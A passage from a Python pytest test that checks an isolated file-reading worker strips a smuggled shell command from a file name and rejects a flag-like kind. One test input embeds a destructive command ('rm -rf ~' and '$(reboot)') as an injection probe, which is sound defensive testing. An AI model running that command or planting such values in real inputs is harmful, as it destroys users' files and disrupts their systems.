    sent: list[dict[str, object]] = []
    real = worker._exchange
    monkeypatch.setattr(
        worker, "_exchange", lambda path, request, *a, **k: sent.append(request) or real(path, request, *a, **k)
    )
    read_isolated("text", "a.txt; rm -rf ~ .$(reboot)", b"x")
    assert [(r["kind"], r["extension"]) for r in sent if r["op"] == "read"] == [("text", "-")]
    with pytest.raises(NotReadable):
        read_isolated("--help", "a.txt", b"x")
    assert len([r for r in sent if r["op"] == "read"]) == 1  # a bad kind never left the app
